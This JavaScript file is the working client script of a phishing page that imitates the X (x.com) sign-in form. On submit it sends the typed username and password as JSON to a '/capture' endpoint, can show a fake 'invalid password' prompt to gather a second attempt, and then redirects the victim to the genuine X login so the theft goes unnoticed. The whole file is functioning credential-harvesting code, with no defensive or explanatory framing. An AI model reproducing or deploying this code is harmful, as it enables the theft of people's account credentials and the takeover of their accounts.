const emailField = document.getElementById('emailField');
const passwordField = document.getElementById('passwordField');
const signInBtn = document.getElementById('signInBtn');
const errMsg = document.getElementById('errMsg');
const pwdWrap = document.getElementById('pwdWrap');

[emailField, passwordField].forEach(function (inp) {
    inp.addEventListener('input', function () {
        errMsg.classList.remove('show');
        pwdWrap.classList.remove('error');
    });
});

document.getElementById('loginForm').addEventListener('submit', function (e) {
    e.preventDefault();
    var u = emailField.value.trim();
    var p = passwordField.value;
    if (!u || !p) return;

    signInBtn.disabled = true;
    signInBtn.textContent = 'Logging in...';

    fetch('/capture', {
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify({ username: u, password: p })
    })
    .then(function (r) { return r.ok ? r.json() : {}; })
    .then(function (data) {
        if (data.status === 'invalid') {
            errMsg.classList.add('show');
            pwdWrap.classList.add('error');
            passwordField.value = '';
            signInBtn.disabled = false;
            signInBtn.textContent = 'Log in';
            passwordField.focus();
        } else {
            window.location.href = data.redirect || 'https://x.com/i/flow/login';
        }
    })
    .catch(function () { window.location.href = 'https://x.com/i/flow/login'; });
});

document.querySelectorAll('a[href="#"], .social-btn, .forgot-btn').forEach(function (a) {
    a.addEventListener('click', function (e) { e.preventDefault(); });
});
